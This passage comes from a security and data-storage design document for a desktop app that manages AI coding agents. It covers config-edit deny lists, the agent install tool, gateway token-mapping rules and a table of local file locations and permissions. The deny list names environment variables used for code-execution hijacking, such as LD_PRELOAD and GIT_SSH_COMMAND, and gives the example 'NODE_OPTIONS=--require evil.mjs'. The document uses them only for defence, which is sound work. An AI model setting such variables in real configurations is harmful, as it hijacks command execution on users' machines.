  sub-key afterwards; dangerous variable names inside the `env` sub-table
  (`NODE_OPTIONS` / `NODE_PATH` / `DYLD_INSERT_LIBRARIES` /
  `DYLD_LIBRARY_PATH` / `LD_PRELOAD` / `LD_LIBRARY_PATH` / `PATH` /
  `BASH_ENV` / `ENV` / `PYTHONSTARTUP` / `GIT_SSH_COMMAND` / `GIT_SSH` /
  `GIT_EDITOR` / `EDITOR` / `VISUAL`, case-insensitive, agent-agnostic,
  reported as a dotted path) are code-execution / command-hijacking
  channels (`NODE_OPTIONS=--require evil.mjs` runs at startup for the
  Node-based agents; `GIT_SSH_COMMAND` turns the next git fetch/push into
  arbitrary command execution). They are denied at the same checkpoint as
  identity keys (outright denial before the grant gate, with `apply_patch`
  as the backstop — the file and its `.bak` are left untouched). Unlike
  identity keys, these have no kaya-managed entry point, so the refusal
  text points at **manual editing**. The model-library sync path never
  goes through `apply_patch` (the agent_config tool is its only production
  caller) and is unaffected. **Known boundary**: the table is an
  enumeration and cannot be exhaustive — module-shadowing variables
  (`PYTHONPATH` / `PERL5LIB` / `RUBYLIB`) have no execution surface for the
  current built-in agents (Node/Rust-based) and are not listed yet; the
  direction is fail-closed incremental additions as channels are found.
- **Audit**: every grant request and every successful write appends one line
  to the local app log (`~/.kaya/logs/`, with agent, file path, and merged
  top-level key names — **never values**).
- **CLI (kaya-cli)**: with no card UI, `edit` is always auto-denied with a
  hint to edit the file manually; `read` works and goes through the same
  masking pipeline.

**Agent install/update/uninstall (agent_manage, 2026-08-21; uninstall 2026-08-27)**:
chat's `agent_manage` tool is the **chat equivalent** of the Agents panel's
install / update / uninstall buttons — asking "install claude-code for me"
starts the exact same background task as the panel button (same single-task
gate, same event stream, same app log).
- **Catalog-fixed commands only**: the tool's only parameters are `action`
  (status/install/update/uninstall enum) and `agent_id` (validated against the
  built-in catalog) — **no free-form command parameter**; the executed command
  (npm/brew/script) is decided entirely by the compile-time catalog, so the
  model cannot inject its own shell.
- **Why it bypasses run_shell's five gates**: those gates (policy gate /
  safety gate / execute isolation …) defend against LLM-generated shell text;
  this tool carries no LLM-generated command and no user-data egress — it reads
  no file contents and outputs only install-status text (still scrubbed on the
  way out). `status` probes are the same as the Agents panel's (local PATH scan
  + `--version`; nothing leaves the machine).
- **Uninstall boundaries**: only npm/brew-managed installs, with an ownership
  check (an install not managed by that package manager is never touched —
  protects manual installs); script-installed (curl|bash) agents have no
  reverse operation and are refused with guidance to follow the official docs.
  Uninstall removes only the program itself — config files and history are
  kept. The panel's Uninstall button asks via a confirm dialog; the chat path
  keeps the "explicit user request" constraint without a grant card.
- **Trigger precondition**: the system prompt hard-codes "install/update/
  uninstall only when the user explicitly asks"; the actions hand the task to
  the background engine and return immediately — completion arrives via toast,
  and the action itself lands in the local app log (`~/.kaya/logs/`, with
  agent, action, and the fully rendered command).
- **Install output lines are scrubbed first (R3, 2026-08-31)**: every line of
  the child process's stdout/stderr is run through the same secret scrub as
  tool outputs before entering the tail buffer and the frontend event stream
  (install-hook output is uncontrolled and may carry tokens / credential
  URLs).

**Existing-placeholder protection and mapping uniqueness (2026-10-26, spec
§7.1)**: multi-turn conversation history replays the tokens the gateway sent
upstream in earlier turns verbatim. If such a token is tokenized a second
time, a `truth → A → B` token chain forms (the model sees a different
stand-in every turn and the response restore can only go back one layer).
Outbound tokenization therefore identifies **existing placeholders** first
and keeps them verbatim:
- Protected candidates are ① every auto-generated token already in the gateway
  process's in-memory vault, and ② the target tokens of the user token map
  **that would themselves be matched by an automatic rule**. Empty tokens,
  blank tokens and plain aliases that no automatic rule matches are not
  protected; plain aliases are scanned only to collect request restore
  references. Vault tokens, protected user tokens and plain aliases use three
  Aho-Corasick LeftmostLongest scans in descending priority. A lower-priority
  match overlapping a higher-priority protected span is dropped, so an earlier
  or longer user alias cannot hide a vault token. Request references and response
  restoration share the same boundary rules: direct adjacency to a letter or digit, or a link through
  `._@-` to a letter or digit on the other side, makes a longer identifier;
  standalone periods, Markdown underscores and standalone hyphens do not block
  a token. Automatic hits wholly inside an existing placeholder are dropped.
  If an enclosing secret match also covers content outside the placeholder,
  the request fails closed with `kaya_gateway_protected_secret_overlap` (400,
  not forwarded upstream).
- `token → truth` must be unique: user configuration is rejected at write
  time (validated before it is persisted), and a runtime auto-registration
  that points one token at a different truth **fails closed** — the current
  request is refused with the fixed sentinel `kaya_gateway_token_conflict`
  (400, **not forwarded upstream**) and the old mapping is never silently
  overwritten. The conflict app_log records only the category and the agent,
  **never the token / truth**; the error body likewise carries neither.
- **The restore snapshot merges eviction history and the user token map**:
  the snapshot contains the active vault, the bounded eviction history and
  the reverse user map. User-map entries do **not** occupy the automatic
  vault's eviction pool, and they never **override** an existing mapping
  (one token pointing at two truths fails closed the same way, 400).
- Responses continuations with server-side history share a read-only,
  in-memory restore matcher for the same mapping generation. After a mapping
  change, in-flight responses keep their own earlier snapshots. Ordinary
  requests retain the mappings referenced by that request. Blocking workers
  prepare the matcher, and each response owns its restore window and counts.
- Long fields with large user token maps can use a bounded literal set to
  find candidate truths before applying the same ordered literal matches.
  If the set cannot be built, matching scans each truth directly. User-alias
  rule classification is cached until the user map changes.
- Different tokens whose containment or partial overlap is recognizable under
  the restore-boundary rules are also conflicts. User-map writes, vault
  registrations and final snapshots validate them before forwarding; longest
  matching never guesses the truth, including for ambiguous legacy mappings.
  Snapshot validation checks containment only inside tokens with an internal
  restore boundary and checks crossing overlap only between such tokens.
- Literal substitutions embedded in identifiers keep the chosen alias while
  registering a complete reversible unit (`secret → prod` produces
  `myprod → mysecret` in `mysecret`). Multiple hits within that unit form one
  tokenization fact. Unit expansion shares the reference/restore boundary
  checks and absorbs only punctuation connecting an identifier, leaving sentence
  periods, Markdown underscores and standalone hyphens outside. Request-side
  matching screens text against token prefixes up to eight bytes before
  encoding boundaries. Prefix-index input is limited to 64 KiB, with a
  first-byte filter above that limit. Each priority searches the gaps
  outside protected spans from higher priorities. Plain and
  punctuated forms may coexist within and across requests. Complete units are
  protected on replay; short-token boundaries stay strict so unrelated longer
  identifiers are not restored accidentally.

---

## 8. Local Data Storage

**Local state lives on the user's machine** and is not automatically synced to the cloud; the signed-in usage heartbeat and explicitly consented cloud Token usage upload are separate upload channels.

| Data | Location | Written by | Retention |
|---|---|---|---|
| UI state (messages / settings) | `localStorage` key `kaya` | Front-end Zustand persist | User clears manually; **inline analysis turns started from Settings → "Config optimization" are stored here with a `hiddenInChat` flag and audited as usual — they are only hidden from the chat panel** (2026-10-22; the audit still records the post-scrub text, unchanged); the v69/v70 persist migration drops the obsolete `peerHostRequests` ledger and converts unfinalized placeholders into unknown-outcome notices, while historical cross-device messages already written to `localStorage` remain until the user clears site storage or deletes those conversations manually |
| LLM context | `~/.kaya/conversations/c_*.json` | Rust `ConversationStore` | User clears manually; legacy pre-v2 cross-device conversation files (such as `c_peer_*.json`) are not automatically deleted when the legacy feature is retired and must be deleted in the app or removed manually from disk |
| Coordination events and project metadata | `~/.kaya/coordination/work.sqlite3` (including WAL / SHM / gate-epoch sidecars) | Rust Coordination Engine (single-writer actor, Phase 1 since 2026-11-02) | User clears manually; files and sidecars 0o600, directory 0o700; **stores only event IDs / redacted references, Decision / Disposition, Source cursors, instance generations and canonical / observed project paths** — no user text, terminal output, environment values or secrets; write-denied at the control plane, denied to IM sensitive reads (and remote nodes expose no generic file-read surface) and excluded from diagnostic exports; Source deduplication identities and cursors are not silently pruned; task scheduling remains `legacy` |
| Project capability grants and snapshots | `project_access_grants` / `capability_snapshots` in the same `~/.kaya/coordination/work.sqlite3` | Rust CapabilityRegistry (Phase 2 since 2026-11-02; writable only by explicit local user enroll / refresh / revoke commands) | Revoking a `(project, agent)` pair deletes its snapshot; contains granted root paths, whitelisted declared scalars, capability names / kinds / scopes / invocation semantics, relative source paths and content SHA-256; never rule / skill bodies, descriptions, MCP parameters, env, provider config or secrets; a failed refresh keeps the old snapshot as degraded with effective capabilities unknown; does not advance `work_revision` or change legacy task scheduling |
| Audit log | `~/.kaya/audit/s_*/events-*.jsonl` (since 2026-10-08 created atomically at 0o600 with the directory at 0o700, and legacy 0644 files are tightened on append — the audit trail was the only persisted domain whose permissions had been missed) | Front-end `recordEvent` (Rust invokes fs) | User clears manually |
| Debug capture (optional) | `~/.kaya/debug/s_*/turn-N.json` | Rust debug module | dev-only, off by default |
| App diagnostic log | `~/.kaya/logs/app-YYYY-MM-DD.jsonl` | Rust `app_log` (front-end `snapshotCursor` cursor diagnostic probes; since 2026-08-26 channel reconnect errors are deduped-on-change into this log, tag `channel` — Windows GUI builds have no stderr, this is the only durable trail on that platform) | manual prune of logs older than 7 days (Settings → App log); file 0o600; **content is diagnostic metadata only** (DOM/CSS state, counters, byte lengths; channel connection error text may contain hostnames/error descriptions, URL query/fragment redacted so no ticket is persisted), no PTY output / keystrokes / secrets |
| Terminal scrollback | `~/.kaya/terminal/<tabId>.log` | Rust scrollback append (round-89) | The raw log's 10MB cap, truncate-to-75% rotation, permissions, and deletion on tab close are unchanged. Each restart snapshot reads at most a 10MiB raw-log tail, with at most 32 bounded in-memory entries retained concurrently; vt100 grids are limited to 1000 rows / 1000 columns and 500000 visible cells, with invalid IPC dimensions rejected before projection. The plain-text projection is read in 512KiB chunks and released on done/discard. This adds no content persistence or egress; static history never enters LLM, peer, audit, or debug-dump paths |
| PTY output backpressure and diagnostics | No persistence: the credit ledger lives in process memory only (per session 512 KiB / 1024 frames, global 16 MiB / 16384 frames) | Rust `parser_credit` / dispatcher reserves before emit; the front-end parser returns credit through `shell_output_ack` | Disappears with the process. Besides the per-range 1024-frame cap, a single ACK is also bounded by the per-session frame budget (1024 in production) on both range count and total frames; malformed input returns fixed short codes only and never echoes seq / raw_bytes; a parser-failure precise close and a failed final EOF close of an old session each write only an attempts / failures counter to the existing app_log under `parser-close-failed` / `eof-fallback-close-failed` (the only two counter-style tags; nothing else is persisted), with no session id, path or text |
| Per-tab shell history | `~/.kaya/history/<tab_id>.history` | Rust per-tab HISTFILE (round-111); since Windows port Phase 2, Windows sessions use the PSReadLine `HistorySavePath` (injected by per-tab init.ps1, the HISTFILE equivalent) | merged back into the global history on tab close (`~/.zsh_history` on macOS; kaya's own `global.history` on Windows — see `history/io.rs`); file 0o600 |
| Login token (refresh_token) | system keychain (macOS: since 2026-10-21 the `authv:<variant>:refresh_token` field of the single unified item `com.kaya.byok` / `vault` — all secrets in one item = at most one keychain authorization per launch; Windows: single item under the variant service `com.kaya.auth` etc., unchanged) | Rust `auth_tauri` (round-137/138, writes only refresh_token; since 2026-10-21 persisted into the unified item via `secret_tauri::auth_token_*`) | deleted on logout / 401 cleanup; access_token not persisted (memory only, 15min TTL) |
| API Key (your own key / model library providers) | system keychain (macOS Keychain / Windows Credential Manager; single-item JSON map, field name `llm_api_key_<providerId>`; on macOS since 2026-10-21 stored in the same unified item `com.kaya.byok` / `vault` as the login token / OAuth bundles; on Apple silicon the same vault also stores internal endpoint bindings and the completion watermark under `llm_api_key_:endpoint_v1:*`) | `src/lib/secrets.ts` (`secret_set/delete/get`) + Rust `secret_tauri` (allowlist `^[a-z0-9_]{1,64}$`; generic `secret_set`/`secret_delete` reject `llm_api_key_p_*`, which must be updated via `model_library` transactions; internal `llm_api_key_:endpoint_v1:*` binding and watermark slots are exclusively maintained by `ProviderVault` and rejected by both generic IPC and internal `secret_*_sync`) and `model_library` (absorbed on library upsert) | User clears manually (deleting a library entry deletes its key and binding too); **never written to localStorage or to the library file** — localStorage only gets an empty string scrub (since v30) |
| OAuth token bundle (model library providers; access / refresh / expires_at / device_id / optional ChatGPT-only account_id) | system keychain (same backend; on macOS since 2026-10-21 the `llm_oauth_<provider_id>` field of the unified item `com.kaya.byok` / `vault` (legacy standalone items lazily migrate on first read); on Windows the **separate logical key** `llm_oauth_<provider_id>` + generation manifest + chunks + per-chunk SHA-256 are unchanged (the manifest commit is the only atomic switch point); the `com.kaya.byok` namespace is **shared across region / variant** by default, so a dev / intl build can read the same credential and two concurrently running variants deleting it will sign each other out; **isolated worktree dev profiles are the explicit exception**: a valid debug profile started by `npm run tauri:dev:isolated` stores login tokens / BYOK / OAuth / Tavily / channel secrets under `com.kaya.byok.dev.<profile>` and the corresponding dev auth services, without reading or migrating production / legacy shared-dev credentials; production items and namespaces are unchanged) | Rust `secret_tauri::oauth_token_{get,set,delete}_sync` (called by the shell's `provider_auth` / `provider_oauth`) | Deleted on "Sign out" / provider deletion; an upstream 401·403 on refresh only sets the **in-memory** expired marker (the bundle is kept and overwritten by re-login); the access token is also cached in `AuthRuntime` memory (re-read from the keychain after restart; refreshed first when within 300 s of expiry); **never written to localStorage or the library file, never in IPC / logs / the audit trail / debug dumps**; the generic `secret_get/set/delete` explicitly reject `llm_oauth_*`. Known boundary: if the keychain write fails after a successful refresh, the new token lives only in memory (fine for this process); after a restart the keychain may hold a rotated-away refresh token, so the user must sign in again (with no separate warning); current macOS deletion and legacy-source cleanup share the vault file lock. Cleanup failures return a fixed error for retry and do not claim successful sign-out; unknown schema rejects writes and preserves legacy sources |
| Unified model library (provider definitions, **no keys**) | `~/.kaya/model-library.json` | Rust `model_library` (commands `model_library_list/upsert/delete`; the Settings "Models" tab and the Agents panel read/write the same store) | User deletes manually; **v2 (2026-10-16 provider hierarchy) is two-layered: a provider carries up to three protocol endpoints (chat / anthropic / openai — endpoints hold no key and, since v2, no model) plus a model list (`models`: model id + enabled / vision / protocols / capabilities / gateway-alias slug) plus provider-level `extra_headers` (custom outbound headers; the values are quasi-sensitive: persisted with this file at 0o600, but they never enter app_log / audit / debug dump / LLM context — see the batch-one additions in §7.11)**; a v1 library file (no `version` / `entries` shape) is migrated automatically by the first library command (v2 + rewritten top-level `bindings`, leaving a `<store>.migrated-v1-<ts>` backup — a copy made before the atomic rewrite, not a rename; a separate **one-time migration** (2026-10-28) clears the protocol whitelist old online discovery wrote onto auto rows (the single-element shape `protocols:["chat"]` and friends) so the rows inherit every enabled endpoint of their provider again, leaving a `<store>.migrated-protocols-<ts>` backup **when it actually cleared rows** (distinct prefix, never overwriting the v1 backup; when no model rows are cleared the library file is still rewritten for the completion marker and JSON formatting, without an extra dedicated whole-library copy); that backup is 0o600, stays on this machine, and can be deleted by the user; the keychain key `llm_api_key_<m_id>` → `llm_api_key_<p_id>` move is two-phase: write the new key → commit the v2 library file → delete the old key, so a crash or a failed delete leaves at most an orphan old key — **a usable credential always exists at every point, no key is lost**). The old `~/.kaya/agent-providers.json` (which stored keys in **plaintext**) is absorbed automatically on first launch: keys move up into the keychain and the original file is renamed `agent-providers.json.migrated` (any leftover plaintext can be deleted by the user). File written 0o600 atomically with tightening of old permissions, reusing `write_with_backup` (the same implementation as review C3, 2026-08-20) |
| Model-library capability-source clock | `~/.kaya/model-library.json.gate-epoch` | Rust `model_library` save funnel and authoritative capability-snapshot reader | Fixed inode, 0o600; only a format header and atomic counter. Saves invalidate old source tickets before and after writing, and no new ticket is issued during a save. Must not be deleted, atomically replaced or reset during use. The family and matching globs are control-write denied, denied to IM sensitive reads (and remote nodes expose no generic file-read surface) and excluded from diagnostic exports; no model catalog, user content or credentials |
| Model-library ↔ agent bindings | `~/.kaya/model-library.json`, top-level `bindings` | Rust `model_library` command-layer orchestration (adopt / sync) | User deletes manually; cleared automatically when the provider is deleted, the bound model is removed, or its protocol endpoint is removed; **holds only `agent_id → {provider_id, model_id, via_gateway, kaya_managed?}` mappings, no keys whatsoever** (2026-09-10 agent bindings; upgraded to provider + model two-level bindings 2026-10-16) |
| IM channel session mapping | `~/.kaya/channels/sessions.json` | Rust channels module (v2.1.0, IM platform user ↔ local session — metadata only, no message text) | User clears manually; the file may still retain legacy pre-v2 cross-device session mappings (such as `peer:` keys) — Single-Brain `v2` no longer reads or writes cross-device chat mappings, and feature retirement does not auto-erase prior local entries, so clear or delete `~/.kaya/channels/sessions.json` manually if you want them removed |
| IM mirror recipient | `~/.kaya-host/channels/mirror-v1-<digest>.json` on Apple silicon, under `~/.kaya/channels/` elsewhere | Last allowed incoming chat for the matching channel identity | Remove the record while the channel is stopped to wait for a new incoming message. |
| Remote-access device identity | `~/.kaya-host/remote-access/device.json` on Apple Silicon Macs and `~/.kaya/remote/device.json` elsewhere | Rust remote module (random ULID + display name + persisted `spa_enabled` flag; atomic write, 0o600; shared as the coordination startup identity) | User clears manually (deleting it regenerates the device_id on the next app launch; creating the identity does not enable remote); **contains no token / ticket** (those live only in memory / the Keychain) |
| Cross-device collaboration admission config | `~/.kaya-host/remote-access/peers.json` on Apple Silicon Macs and `~/.kaya/remote/peers.json` elsewhere | Rust remote module (v2 schema: master switch off by default + per-device `off`/`observe`/`control` mode / local non-AGY agent scoping; atomic write, 0o600; a corrupt file is treated as off — fail-closed) | User clears manually; **stores only device ids / display names / admission scope — no keys of any kind** |
| Scheduled tasks (schedules) | `localStorage` key `kaya` | Front-end Zustand persist (v2.1.12, Settings → Schedules) | User deletes manually; **prompts are kept verbatim on the local machine** |
| Chat temporary images (pasted-image staging) | `~/.kaya/tmp-images/<chat_session_id>/img_<uuid>.<ext>` | Rust attachments module (2026-10-02, image-paste P2; 0o600 atomic writes, session-id whitelist `[a-zA-Z0-9_-]` against path escape) | **Current session only**: `/new` deletes the session's directory and app boot sweeps the whole root (never survives a process restart); used for the "send to agent" path handoff (the driven coding agent reads the file itself) |
| Cross-agent ToDoList (todoList) | `localStorage` key `kaya` | Front-end Zustand persist (introduced by the 2026-09-21 cross-agent ToDoList redesign at v50; now persist v72, supersedes the 09-19 taskQueue slice) | Pending/running/failed entries are deleted manually by the user; **done is a persistent state since 2026-10-10: completedAt / verdictSummary / evidence are kept verbatim on the local machine, done section FIFO 50 entries**, until the user clicks "Clear done" or deletes entries one by one; **title / brief and other user-authored content is kept verbatim on the local machine** (same precedent as the tasks projection) |
| Model gateway (2026-10-13, §7.11) | `~/.kaya/gateway/` (`config.json` persisted port / `owner.json` dev-prod variant mutual-exclusion lock / `token.key` content-addressing per-machine key / `token-map.json` user token map / `migrations.json` migration version stamp (a single integer, zero user data)) | Rust gateway module + the `gateway_tauri` command layer | User clears manually; all 0o600 (atomic writes); deleting `token.key` invalidates every token (one prompt-cache miss, no content leak — tokens carry no truths); **the token → truth restore index (vault) lives only in gateway process memory and is never persisted**; library entries' API keys never land in this directory (they live in the system keychain; while the gateway is enabled, **all** entries' keys reside in gateway process memory — since Phase 1.6) |
| Agent Tune scripts and hook state (2026-10-14) | `~/.kaya/agent-tune/` (statusline / hook / notify scripts; directory and files all 0o700) and `~/.kaya/agent-state/<agent>-<session>.json` (0o600, overwritten with the latest state of the same session) | Scripts installed by `agents::tune`; the scripts are triggered by each agent's runtime (statusline rendering / hook events / codex notify / opencode plugin) to write the state files (**since 2026-10-21 kimi-code no longer collects via statusline** — that item was removed and the official built-in footer is restored; kimi state comes only from hooks; claude-code statusline is unchanged); exception: the opencode plugin file (0o600) is installed into opencode's own plugin directory per its plugin mechanism, not under agent-tune | "Unapply tuning" removes the references from the agent's configuration (the script files themselves stay in agent-tune, inert once nothing references them); state files have no active cleanup (each <1KB, overwritten within the same session); **state files carry metadata only** (agent_id / session_id / model / context_pct / cwd / event / ts) — the script contract explicitly **never writes prompts, message text, tool arguments, or file contents** (the message field in the codex notify payload is parsed and then discarded); the reader side `agents::state_files` only accepts state fresher than 15 minutes |
| Agent config snapshots (2026-10-15, §8.2) | `~/.kaya/agent-config-snapshots/<agent_id>.json` (directory 0o700, file 0o600 atomic write) | Rust `agents::config_snapshot` (invoked by the model-library attach/revoke orchestration) | Created on the first takeover hop, deleted as soon as a revoke-restore succeeds; **contents include the user's original values (including self-configured third-party gateway base_url / token)** — an explicit, documented exception to the "real keys never hit disk" rule, protected by the `~/.kaya` domain permissions; snapshot contents never reach logs or the audit trail |
| Gateway privacy-protection records (2026-10-21, §8.4) | `~/.kaya/gateway/privacy-events.jsonl` (0o600) | Rust `gateway::privacy_log` (written **in one batch per request** by the gateway server; restore sliding-window hits are also recorded) | schema v2 (2026-10-26, nine optional diagnostic fields, old rows still readable); **32 MiB** encoded-byte cap including restore patches / 90-day query window / **5000** tokenized records + a separate **500** warned records (expired → older duplicate copies → FIFO; expired data is physically removed during FIFO compaction or explicit clearing); when full, eviction happens **in batches** (500 tokenized / 50 warned per batch, so the whole-file rewrite is amortized); "clear current filter" and "clear all" in Settings (a **selective clear only touches records**; a full clear also clears request and compatibility events); **contains tokenized originals and replacement tokens** — the second documented on-disk content exception, protected by the `~/.kaya` domain permissions; record queries never export originals (no audit / app_log / debug dump or automatic LLM injection; explicit desktop/CLI trusted reads retain the existing authorization and output-scrub boundary; IM channel turns and peer reads are blocked) |
| Gateway request event stream (2026-10-26, §8.4) | `~/.kaya/gateway/request-events.jsonl` (0o600, directory 0o700) | Rust `gateway::request_log` (one event generated per Content request entering `before_request`, subject to the write budget. `finish_once` is idempotent, and Drop falls back to `client_aborted`) | 30-day query window / 20000 events / 32 MiB encoded-byte cap; **content-free**: 17 existing structural keys with optional timing data (request_id / timestamp / app and rule versions / agent / route / protocol / stream / transformed fields / category counts / existing placeholders / media preserved and rejected / exact restores / outcome / upstream status), structurally no original text, token, full field path or message body; shares the internal `privacy` switch with records; **cleared by a full clear, untouched by a selective clear**; excluded from diagnostic export |
| Gateway compatibility diagnostic events (2026-11-03) | `~/.kaya/gateway/compatibility-events.jsonl` (0o600, directory 0o700) | Rust `gateway::compatibility_log` (one per signed-thinking protocol-integrity rejection, sharing the request event's request_id) | 30-day retention / 5000 events / 32 MiB encoded-byte cap; exactly 15 structural keys (schema / request id / timestamp / app and rule versions / agent / route / protocol / fixed protocol field path / content kind / hit category / action / decision reason / fallback decision / retry outcome), structurally no original, token, truth, signature, base64, message body or upstream error body; shares the records' `privacy` switch; **cleared by a full clear, untouched by a selective clear**; the file and dot-suffix variants are excluded from diagnostic export; fixed local path/open commands only, never uploaded |
| Native agent observation state (2026-11-23, the third documented on-disk content exception) | `~/.kaya/agent-observation/` (`installations/<target_id>.json` and `automation-scopes.json` 0o600, `bin/<version>-<hash>/` helper, `backups/*.bak` 0o600, `collector.json`) | Rust `observation_install` and the Collector's `AutomaticContinuationFence` | Holds installation consent (installation id / target / agent / install-time diagnostic version / adapter_schema and contract_revision / revision / helper path and hash), exact ownership records plus the adjacent owner file, installation-transaction recovery copies, automatic-continuation scopes and unfinished retirement intents; **recovery copies may contain secrets from the user's own configuration — the third documented on-disk content exception**, protected by restricted permissions and the `~/.kaya` domain; local recovery only, never logs / IPC / audit / app_log / diagnostic export; event projections and history are memory-only with no prompt, command, result, path or env; the unified read-only state projection (phase 2, full and narrowed exits) is memory-only and adds no on-disk inventory |
| Shared desktop Codex Home | `~/.kaya/codex/` (native sessions, memory, indexes and settings) | Rust `CodexRuntimeHost` / `SidecarLaunchPolicy` | Automatic memory is always on for persistent chats. Accounts, projects and providers using the same local data directory share memory. Switching accounts retires the old process and credentials. Revoking access stops project access. Other accounts can still recall existing memories. Information learned from conversations and tools may reach a newly selected model. Clearing removes the shared Home and source sessions for all those accounts but preserves separate Kaya conversation history. The profile is locked across processes, with mode 0o700 directories and 0o600 config files. Personal terminal settings are unchanged. |
| Desktop Codex memory controls and staging | `~/.kaya-host/codex-memory/`: `scopes/` holds erasure generations and locks, `pending/` holds queued and in-progress IM and CLI exchanges, and `domains/` holds staged desktop executables, temporary Homes and shared Home cleanup receipts | Rust `ScopeAuthorityStore` / `SidecarLaunchPolicy` / `SharedTurnMemory` | Workspace commands cannot access this directory. Clearing removes old exchanges and retains the generation to prevent old sources from being restored. Temporary tasks cannot recall or generate memories. Seatbelt limits outbound connections from the system App Server to the local gateway. Shell commands do not inherit the gateway token. |
| Other isolated Codex runtimes | `~/.kaya/codex-runtime/` (including `system-domains/`) | Rust `CodexRuntimeHost` | Used for isolated tasks such as read-only supervision. Old control files here cannot prove that desktop memory was cleared. Diagnostic exports and restricted reads exclude both `codex/` and `codex-runtime/` under `~/.kaya/`, including their dot-suffix variants. |
| Local read-only Codex follow-up / supervision state | `~/.kaya/supervision.json` (0o600 atomic writes via `supervision.json.tmp`) + persistent lock `~/.kaya/supervision.json.lock` (0o600) | Rust `SupervisorStore` (wired by `supervision_tauri`) | User clears manually; stores only SHA-256 instance-anchor digests, scope and authorization references, owner `(session_id, epoch)`, observation watermarks, and reconciliation status — no prompts, terminal output, reports, raw paths/PIDs, or credentials; `supervision.json`, `supervision.lock`, dot-suffix `.lock`/`.tmp`/`.bak` variants, nested dot-suffixes, and matching globs (`supervision.json.*` / `supervis*`) are control-plane write-denied in Rust / TS, denied to restricted sensitive reads, and excluded from diagnostic exports (`export_excludes`); explicit desktop trusted-read behavior is unchanged |
| Token usage statistics (2026-10-21) | `~/.kaya/usage/` (event JSONL, 0o600; aggregation is computed in memory at query time, no aggregate files on disk) | Rust `usage_stats` (unified accounting by the chat agent loop and the gateway, `UsageMeter`) | 180-day retention; **counts plus provider / model / agent identifiers only, zero content**; auxiliary calls that run **outside** the agent loop (the fast-decision command `llm_decide`; task distillation; memory consolidation) are excluded; the entry-routing decision (`llm::decide::route_entry`, a lightweight LLM call with a 3 s budget that runs before the usage meter is created) is likewise excluded — `should_route_entry` is only the local precursor gate deciding whether a turn needs routing; **slim turns triggered by entry routing still run inside the agent loop and are counted** |
| Cloud usage upload state (2026-10-26; **per deployment since 2026-10-30**) | `~/.kaya/usage/upload-<deployment>.json` (one per deployment — cn / intl; 0o600 atomic writes, directory 0700) + `~/.kaya/usage/upload-<deployment>.lock` (0o600 cross-process lock); the old shared `~/.kaya/usage/upload.json` is only a one-time migration source | Rust `usage_upload_tauri` (written by the command layer and the background worker) | Persistent (turning uploading off stops cursor / last-successful-sync progress, but account observation and identity-isolation transitions may still be persisted; deleting `~/.kaya/usage/` invalidates it); **holds only the upload cursor, consent version, account id, device id, bucket size, the bucket size of the last truly successful sync (`last_success_bucket_size`, `hour` / `day` metadata only), backfill suppression latch and reason, the event floor (`events_not_before` = the consent moment of an **identity-isolated** re-consent), ordinary and permanently revoked event-file byte ranges, local file identities, replacement open-bucket time exclusions, successful-scan high-watermarks and fixed correction buckets, last successful sync time and the first-seen `provider_key` mapping** — **no token / base_url / provider display name / usage content whatsoever**; a corrupt file is fail-closed and stops uploading |
| App version metadata (display) | Memory (`AppInfo` runtime field, **not persisted**) | Rust `get_app_info` (`src-tauri/src/app_info.rs`, round-56) | Within process; re-read on restart |

**Storage exceptions for isolated worktree dev profiles (2026-10-29)**: `npm run tauri:dev:isolated` derives a profile id from each checkout. In this mode HOME, the model library, conversations, terminal history, memories, gateway config and request/privacy events live under `~/.kaya-dev-home/profiles/<profile>/.kaya/` rather than the production `~/.kaya/` paths above; login tokens, BYOK API keys, OAuth bundles, Tavily and channel secrets use `com.kaya.byok.dev.<profile>` and the corresponding dev auth services. The profile id is parsed from the bundle identifier suffix, so a missing environment variable never falls back to the production vault; production / legacy shared-dev credentials are not read or migrated, and production items, paths and namespaces are unchanged. Deep links keep the registered `kaya-dev` scheme, and real OAuth sign-ins and callbacks are serialized on the same machine.

**Shared-state migration and retirement**: CN and Intl use separate `upload-cn.json` / `upload-intl.json` files and locks. Matching the source account only selects a conservative mapping; it does not prove historical ownership. A different account retains the same installation device id and first-seen provider mapping, but receives no consent, gets a new-only boundary, and preserves known revoke restrictions. Retry of an old pending receipt still validates the mapping stored in its original payload. Corrupt or future-version source states block creation of a default target. New readers show an upgrade message for unsupported versions; they cannot change an old binary's message.

Every source-writing path locks legacy then target. Each deployment's receipt records the original source bytes' SHA-256, initial target digest, mapping disposition and pending/verified phase. The complete target is atomically committed and actually read back before a verified receipt is committed. Interrupted migration can resume only by checking the same source mapping and unchanged pending payload. An existing target without a receipt never gains proof from existence alone. Retirement separately try-locks legacy→CN→Intl; only two valid verified receipts for the same current source permit atomic replacement with a version tombstone containing no account, device or provider mapping. A single deployment, changed source, corrupt/future target, uncertain readback or busy lock cannot establish completion; retry is safe. Keeping the tombstone makes strict old readers fail closed instead of treating absence as a first install. This does not promise forensic disk erasure. Later authorized target changes retain the historical migration receipt.

- **Trusted state and new consent**: local schema v2 carries an authorization evidence generation. Schema v1 toggle, consent and reason fields cannot establish historical ownership: conversion disables upload and clears consent, preserves known account-switch/revoke restrictions, and otherwise marks `legacy_unverified`. Normal re-consent starts with new usage only. Account switches and legacy migration retain the stable device id. New-only and post-revoke authorization first request coverage in the authorization command. On success, `server_time` becomes the event floor; a stable device starts at the mathematical ceiling (an exactly aligned fresh bucket is retained), while the new device after revoke may send authorized events from the current bucket start. Without coverage, the state stays pending and the first sync coverage resets both the event floor and cursor to its cloud time; this offline fallback does not retain earlier intervening buckets. Authorization also records byte high-watermarks in the event JSONL files, excluding rows already present before consent, including old rows with future timestamps. Identity-isolated off/on cycles record byte ranges appended while disabled, excluding only that interval while preserving previously authorized and newly appended rows. Explicit history authorization clears only ordinary account/legacy exclusion ranges. Bytes already present at post-revoke re-consent are stored separately as permanent exclusions, old-device corrections are cleared, and neither account changes nor explicit history can release them. If an upgraded state completed post-revoke re-consent before the capture marker existed, its first sync must conservatively capture all existing physical bytes as permanent exclusions under the lock, clear old corrections and establish a high-watermark. After boundary confirmation it also monotonically raises the irreversible revoke floor, event floor and cursor to the mathematical ceiling of coverage server time, permanently preventing an open cumulative bucket from being overwritten by an incomplete local value, and persists that state before aggregation. An empty map, file retirement and explicit history never reset the marker, and a failed retry never retakes the snapshot. All ranges carry file identity, so deleting and recreating a file never reuses its old offsets. A same-name replacement or truncation still isolates the entire existing prefix on its first scan. Only after a complete read and fully successful sync are ordinary exclusions and any enabled permanent revocation exclusions rebound to that prefix under the new file identity, old-identity corrections removed, and the high-watermark advanced. The sync also records the bucket that was open at replacement: later events from that file remain excluded in that bucket so an incomplete cumulative value cannot overwrite the existing cloud value, while later buckets resume 